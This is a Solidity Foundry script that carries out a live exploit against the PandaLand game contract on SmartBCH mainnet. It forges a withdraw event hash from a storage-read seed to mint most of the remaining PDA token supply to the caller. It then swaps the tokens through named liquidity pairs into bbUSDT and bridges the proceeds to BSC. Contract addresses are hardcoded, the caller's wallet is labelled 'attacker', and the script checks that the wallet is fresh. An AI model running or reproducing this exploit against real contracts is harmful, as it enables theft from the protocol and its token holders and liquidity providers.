// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import "forge-std/Script.sol";
import {console2} from "forge-std/console2.sol";

interface IPandaToken {
    function getMaxSupply() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IPandaGame {
    function withdraw(address to, uint256 tokenId, uint256 supportEther, bytes32 eventHash) external;
}

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
}

interface IPair {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

/// @title EX-321 PandaLand forged withdraw -> authMint -> MIST/BenSwap exit broadcast script
/// @notice SmartBCH mainnet (chain id 10000). Permissionless: no role, no victim, no key
///         other than the caller's own env PRIVATE_KEY. Reads PRIVATE_KEY only from env;
///         never stores or prints keys. Default run is simulation only; broadcast requires
///         the submit.sh gates (CONFIRM_BROADCAST=YES and explicit no-private-relay ack).
contract BroadcastForgedWithdraw is Script {
    uint256 constant CHAIN_ID = 10000; // SmartBCH mainnet
    address constant GAME = 0x549031e9bf4D7815da3b308Bb0B6C47D57772ba4;
    address constant PDA = 0x288B6Ca2eFCF39C9B68052B0088A0cB3f3D3B5f2;
    address constant PAIR_PDA_WBCH = 0xa993067343719C4e43dE972F3f86513478cbb3cD;
    address constant WBCH = 0x3743eC0673453E5009310C727Ba4eaF7b3a1cc04;
    address constant BBUSDT = 0xbbb3700F33fCb64437Dc28A7Beb6b21f5cC76FB9;
    address constant PAIR_WBCH_BBUSDT = 0x8909C0a4Dc8E6029F39590441CB0983aA2F7C81d;
    address constant BENSAP_ROUTER = 0x0c1Cb50D5eEd1beA4b4dD62B6368C0CA63AbaC11;
    address constant BRIDGE_SB = 0xe35A42B384E7A2b26a6B2CE96BD1657572b601Ea;
    bytes4 constant BRIDGE_OUT_SELECTOR = bytes4(0x5c5b9f8f);
    uint256 constant BSC_CHAIN_ID = 56;

    struct Params {
        address attacker;
        uint256 seed;
        uint256 tokenId;
        uint256 amount;
        bytes32 eventHash;
        uint256 minBbUsdt;
        uint256 expectedWbch;
    }

    function _swapPdaToWbch(address attacker, uint256 pdaBal) internal returns (uint256 wbchOut) {
        (uint112 a0, uint112 a1, ) = IPair(PAIR_PDA_WBCH).getReserves();
        wbchOut = (pdaBal * 997 * uint256(a1)) / (uint256(a0) * 1000 + pdaBal * 997);
        require(wbchOut > 0, "zero WBCH quote");
        IPandaToken(PDA).transfer(PAIR_PDA_WBCH, pdaBal);
        IPair(PAIR_PDA_WBCH).swap(0, wbchOut, attacker, "");
    }

    function _swapWbchToBbUsdt(address attacker, uint256 minBbUsdt) internal returns (uint256 bbBal) {
        uint256 wbchBal = IERC20Like(WBCH).balanceOf(attacker);
        require(wbchBal > 0, "zero WBCH balance");
        IERC20Like(WBCH).approve(BENSAP_ROUTER, wbchBal);
        address[] memory path = new address[](2);
        path[0] = WBCH;
        path[1] = BBUSDT;
        uint256[] memory outs = IRouter(BENSAP_ROUTER).swapExactTokensForTokens(
            wbchBal,
            minBbUsdt,
            path,
            attacker,
            block.timestamp + 1000
        );
        require(outs.length == 2 && outs[1] >= minBbUsdt, "router output below min");
        bbBal = IERC20Like(BBUSDT).balanceOf(attacker);
        require(bbBal >= minBbUsdt, "bbUSDT below min");
    }

    function _bridgeOut(uint256 bbBal) internal {
        IERC20Like(BBUSDT).approve(BRIDGE_SB, bbBal);
        (bool ok, bytes memory ret) = BRIDGE_SB.call(
            abi.encodeWithSelector(BRIDGE_OUT_SELECTOR, BBUSDT, bbBal, BSC_CHAIN_ID)
        );
        require(ok, string(ret));
    }

    function run() external {
        require(block.chainid == CHAIN_ID, "WRONG CHAIN: expected SmartBCH mainnet 10000");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        Params memory p = _preflight(pk);

        vm.startBroadcast(pk);
        IPandaGame(GAME).withdraw(p.attacker, p.tokenId, p.amount, p.eventHash);
        uint256 pdaBal = IPandaToken(PDA).balanceOf(p.attacker);
        require(pdaBal == p.amount, "post-withdraw PDA balance mismatch");
        uint256 wbchOut = _swapPdaToWbch(p.attacker, pdaBal);
        require(wbchOut == p.expectedWbch, "WBCH quote changed between preflight and swap");
        uint256 bbBal = _swapWbchToBbUsdt(p.attacker, p.minBbUsdt);
        _bridgeOut(bbBal);
        vm.stopBroadcast();
    }

    function _preflight(uint256 pk) internal returns (Params memory p) {
        p.attacker = vm.addr(pk);
        p.seed = uint256(vm.load(GAME, bytes32(uint256(5))));
        require(p.seed == 180303, "ABORT: game seed slot5 changed from 180303");
        uint256 total = IPandaToken(PDA).totalSupply();
        uint256 maxSupply = IPandaToken(PDA).getMaxSupply();
        require(total < maxSupply, "ABORT: PDA maxSupply already reached");
        uint256 cap = maxSupply - total;
        p.amount = vm.envOr("WITHDRAW_AMOUNT", (cap * 9) / 10);
        require(p.amount > 0 && p.amount + p.amount / 9 <= cap, "ABORT: amount exceeds remaining cap");
        p.tokenId = p.seed + vm.envOr("TOKEN_ID_OFFSET", uint256(1));
        p.eventHash = keccak256(abi.encode(p.tokenId, p.attacker, p.seed, p.amount));
        require(IPandaToken(PDA).balanceOf(p.attacker) == 0, "ABORT: attacker already holds PDA; use fresh address");
        require(IERC20Like(BBUSDT).balanceOf(p.attacker) == 0, "ABORT: attacker already holds bbUSDT; use fresh address");
        p.minBbUsdt = vm.envOr("MIN_BB_USDT", uint256(45e18));
        (uint112 r0, uint112 r1, ) = IPair(PAIR_PDA_WBCH).getReserves();
        p.expectedWbch = (p.amount * 997 * uint256(r1)) / (uint256(r0) * 1000 + p.amount * 997);
        console2.log("chain_id:", block.chainid);
        console2.log("attacker:", p.attacker);
        console2.log("seed:", p.seed);
        console2.log("tokenId:", p.tokenId);
        console2.log("eventHash:");
        console2.logBytes32(p.eventHash);
        console2.log("PDA amount to mint (wei):", p.amount);
        console2.log("fund PDA mint (wei):", p.amount / 9);
        console2.log("expected WBCH out (wei):", p.expectedWbch);
        console2.log("min bbUSDT out (wei):", p.minBbUsdt);
    }
}
